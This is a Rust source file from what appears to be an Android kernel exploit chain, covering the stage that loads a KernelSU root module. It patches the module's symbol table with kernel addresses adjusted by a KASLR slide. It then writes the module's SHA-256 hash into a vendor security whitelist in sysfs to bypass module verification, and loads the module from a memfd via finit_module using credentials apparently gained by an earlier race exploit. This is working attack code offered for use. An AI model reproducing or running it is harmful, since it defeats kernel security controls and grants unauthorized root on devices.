//! KO prebind + finit_module, and the final verification triple.
//!
//! The bound image keeps its section table: every SHN_UNDEF import found in
//! the static symbol table becomes SHN_ABS with (link address + slide), so
//! the loader resolves it from the symbol value.  The image digest goes to
//! the vendor whitelist (bsp_security) before finit_module, then the module
//! is loaded from an anonymous memfd.

use std::collections::HashMap;
use std::fs;
use std::io::Write;
use std::os::unix::io::FromRawFd;

const SHN_ABS: u16 = 0xfff1;
const SHN_UNDEF: u16 = 0;

extern "C" {
    fn syscall(num: i64, ...) -> i64;
}
const SYS_MEMFD_CREATE: i64 = 279;
const SYS_FINIT_MODULE: i64 = 273;

pub fn load_syms(path: &str) -> Result<HashMap<String, u64>, String> {
    let txt = fs::read_to_string(path).map_err(|e| format!("{path}: {e}"))?;
    let mut m = HashMap::new();
    for l in txt.lines() {
        let l = l.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        let mut it = l.split_whitespace();
        let (n, a) = match (it.next(), it.next()) {
            (Some(n), Some(a)) => (n, a),
            _ => continue,
        };
        let v = u64::from_str_radix(a.trim_start_matches("0x"), 16)
            .map_err(|e| format!("sym {n}: {e}"))?;
        m.insert(n.to_string(), v);
    }
    Ok(m)
}

struct Elf {
    buf: Vec<u8>,
    shoff: usize,
    shentsize: usize,
    shnum: usize,
    shstrndx: usize,
}

fn u16at(b: &[u8], o: usize) -> u16 {
    u16::from_le_bytes(b[o..o + 2].try_into().unwrap())
}
fn u32at(b: &[u8], o: usize) -> u32 {
    u32::from_le_bytes(b[o..o + 4].try_into().unwrap())
}
fn u64at(b: &[u8], o: usize) -> u64 {
    u64::from_le_bytes(b[o..o + 8].try_into().unwrap())
}

impl Elf {
    fn parse(buf: Vec<u8>) -> Result<Self, String> {
        if buf.len() < 64 || &buf[0..4] != b"\x7fELF" || buf[4] != 2 || buf[5] != 1 {
            return Err("not an ELF64 LE image".into());
        }
        Ok(Elf {
            shoff: u64at(&buf, 0x28) as usize,
            shentsize: u16at(&buf, 0x3a) as usize,
            shnum: u16at(&buf, 0x3c) as usize,
            shstrndx: u16at(&buf, 0x3e) as usize,
            buf,
        })
    }
    fn sh(&self, i: usize) -> (u32, u64, u64, u64) {
        let o = self.shoff + i * self.shentsize;
        (u32at(&self.buf, o), u64at(&self.buf, o + 0x18), u64at(&self.buf, o + 0x20), u64at(&self.buf, o + 0x28))
    }
    fn sh_name(&self, name_off: u32) -> String {
        let (_, off, _, _) = self.sh(self.shstrndx);
        let s = &self.buf[off as usize + name_off as usize..];
        let end = s.iter().position(|&c| c == 0).unwrap_or(s.len());
        String::from_utf8_lossy(&s[..end]).into_owned()
    }
    fn find(&self, want: &str) -> Option<usize> {
        for i in 0..self.shnum {
            if self.sh_name(self.sh(i).0) == want {
                return Some(i);
            }
        }
        None
    }
    fn sh_type(&self, i: usize) -> u32 {
        u32at(&self.buf, self.shoff + i * self.shentsize + 4)
    }
    fn sh_link(&self, i: usize) -> u32 {
        u32at(&self.buf, self.shoff + i * self.shentsize + 0x28)
    }
    fn find_type(&self, t: u32) -> Option<usize> {
        for i in 0..self.shnum {
            if self.sh_type(i) == t {
                return Some(i);
            }
        }
        None
    }
}

/// Bind every named SHN_UNDEF import from `syms` (+slide) in place.
/// Returns (bound, missing_names).
pub fn bind(img: &mut Vec<u8>, syms: &HashMap<String, u64>, slide: u64) -> Result<(usize, Vec<String>), String> {
    let elf = Elf::parse(img.clone())?;
    let si = match elf.find(".symtab").or_else(|| elf.find_type(2)) {
        Some(i) => i,
        None => {
            let mut names = String::new();
            for i in 0..elf.shnum.min(40) {
                names.push_str(&format!("{}:{} ", i, elf.sh_name(elf.sh(i).0)));
            }
            crate::race::slog(&format!(
                "finit elf shnum={} shstrndx={} secs=[{names}]",
                elf.shnum, elf.shstrndx
            ));
            return Err("no .symtab".into());
        }
    };
    let ti = match elf.find(".strtab").or_else(|| {
        let link = elf.sh_link(si) as usize;
        if link < elf.shnum && elf.sh_type(link) == 3 { Some(link) } else { elf.find_type(3) }
    }) {
        Some(i) => i,
        None => return Err("no .strtab".into()),
    };
    let (_, sym_off, sym_size, _) = elf.sh(si);
    let (_, str_off, str_size, _) = elf.sh(ti);
    let mut bound = 0usize;
    let mut missing = Vec::new();
    let mut off = 0u64;
    while off + 24 <= sym_size {
        let o = sym_off as usize + off as usize;
        let st_name = u32at(img, o);
        let st_shndx = u16at(img, o + 6);
        if st_shndx == SHN_UNDEF && st_name != 0 && st_name as u64 <= str_size {
            let s = &img[str_off as usize + st_name as usize..];
            let end = s.iter().position(|&c| c == 0).unwrap_or(0);
            let name = String::from_utf8_lossy(&s[..end]).into_owned();
            if let Some(&a) = syms.get(&name) {
                img[o + 6..o + 8].copy_from_slice(&SHN_ABS.to_le_bytes());
                img[o + 8..o + 16].copy_from_slice(&a.wrapping_add(slide).to_le_bytes());
                bound += 1;
            } else {
                missing.push(name);
            }
        }
        off += 24;
    }
    Ok((bound, missing))
}

/// Minimal SHA-256 (FIPS 180-4); only used for the vendor whitelist digest.
pub fn sha256(data: &[u8]) -> [u8; 32] {
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    let mut msg = data.to_vec();
    let bitlen = (data.len() as u64) * 8;
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bitlen.to_be_bytes());
    for chunk in msg.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes(chunk[i * 4..i * 4 + 4].try_into().unwrap());
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16].wrapping_add(s0).wrapping_add(w[i - 7]).wrapping_add(s1);
        }
        let (mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh) =
            (h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7]);
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ ((!e) & g);
            let t1 = hh.wrapping_add(s1).wrapping_add(ch).wrapping_add(K[i]).wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        h[0] = h[0].wrapping_add(a);
        h[1] = h[1].wrapping_add(b);
        h[2] = h[2].wrapping_add(c);
        h[3] = h[3].wrapping_add(d);
        h[4] = h[4].wrapping_add(e);
        h[5] = h[5].wrapping_add(f);
        h[6] = h[6].wrapping_add(g);
        h[7] = h[7].wrapping_add(hh);
    }
    let mut out = [0u8; 32];
    for i in 0..8 {
        out[i * 4..i * 4 + 4].copy_from_slice(&h[i].to_be_bytes());
    }
    out
}

fn whitelist(digest: &[u8; 32]) {
    if let Ok(mut f) = fs::OpenOptions::new().write(true).open("/sys/kernel/bsp_security/khs_num") {
        match f.write_all(b"1") {
            Ok(()) => crate::race::slog(&format!("khs_num=1 ok")),
            Err(e) => crate::race::slog(&format!("khs_num wr: {e}")),
        }
    } else {
        crate::race::slog("khs_num open failed");
    }
    if let Ok(mut f) = fs::OpenOptions::new().write(true).open("/sys/kernel/bsp_security/write_hash") {
        match f.write_all(digest) {
            Ok(()) => crate::race::slog(&format!("khs_hash wr ok {}", hex(digest))),
            Err(e) => crate::race::slog(&format!("khs_hash wr: {e}")),
        }
    } else {
        crate::race::slog("khs_hash open failed");
    }
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

/// Bind `ko_path` with this run's slide, whitelist its digest, load it from
/// a memfd and report.  Must run in the process that holds the raced creds.
pub fn finit_bound(slide: u64, ko_path: &str, syms_path: &str, params: &str) -> bool {
    let syms = match load_syms(syms_path) {
        Ok(m) => m,
        Err(e) => {
            crate::race::slog(&format!("finit syms: {e}"));
            return false;
        }
    };
    let mut img = match fs::read(ko_path) {
        Ok(v) => v,
        Err(e) => {
            crate::race::slog(&format!("finit read {ko_path}: {e}"));
            return false;
        }
    };
    let (bound, missing) = match bind(&mut img, &syms, slide) {
        Ok(v) => v,
        Err(e) => {
            crate::race::slog(&format!("finit bind: {e}"));
            return false;
        }
    };
    crate::race::slog(&format!("finit bound={bound} missing={}", missing.len()));
    for n in missing.iter().take(8) {
        crate::race::slog(&format!("finit missing_sym {n}"));
    }
    let digest = sha256(&img);
    whitelist(&digest);
    let name = b"ksu\0";
    let fd = unsafe { syscall(SYS_MEMFD_CREATE, name.as_ptr() as i64, 0i64, 0i64, 0i64, 0i64, 0i64) };
    if fd < 0 {
        crate::race::slog(&format!("finit memfd rc={fd} errno={}", std::io::Error::last_os_error()));
        return false;
    }
    let mut f = unsafe { fs::File::from_raw_fd(fd as i32) };
    if let Err(e) = f.write_all(&img) {
        crate::race::slog(&format!("finit memfd write: {e}"));
        return false;
    }
    let cparams = match std::ffi::CString::new(params) {
        Ok(c) => c,
        Err(_) => return false,
    };
    let rc = unsafe {
        syscall(
            SYS_FINIT_MODULE,
            fd as i64,
            cparams.as_ptr() as i64,
            0i64,
            0i64,
            0i64,
            0i64,
        )
    };
    let e = std::io::Error::last_os_error();
    crate::race::slog(&format!("finit rc={rc} errno={e}"));
    if rc == 0 {
        if let Ok(m) = fs::read_to_string("/proc/modules") {
            let live = m.contains("kernelsu");
            crate::race::slog(&format!("finit kernelsu_live={live}"));
            return live;
        }
    }
    false
}

pub fn stage_bind() -> bool {
    let path = std::env::var("P3_FINIT").unwrap_or_else(|_| "/data/local/tmp/ksu.ko".into());
    let _ = std::env::var("P3_FINIT_SYMS");
    let img = match fs::read(&path) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("read {path}: {e}");
            return false;
        }
    };
    println!("img len={} shoff={:#x} entsize={} shnum={} shstrndx={}", img.len(), u64at(&img, 0x28), u16at(&img, 0x3a), u16at(&img, 0x3c), u16at(&img, 0x3e));
    match Elf::parse(img) {
        Ok(e) => {
            for i in 0..e.shnum.min(70) {
                let (nm, off, size, _) = e.sh(i);
                println!("sec {i} name={} type={} off={off:#x} size={size}", e.sh_name(nm), e.sh_type(i));
            }
            true
        }
        Err(err) => {
            eprintln!("parse: {err}");
            false
        }
    }
}

pub fn stage_verify() -> bool {
    let live = fs::read_to_string("/proc/modules").map(|m| m.contains("kernelsu")).unwrap_or(false);
    println!("kernelsu_live={live}");
    live
}
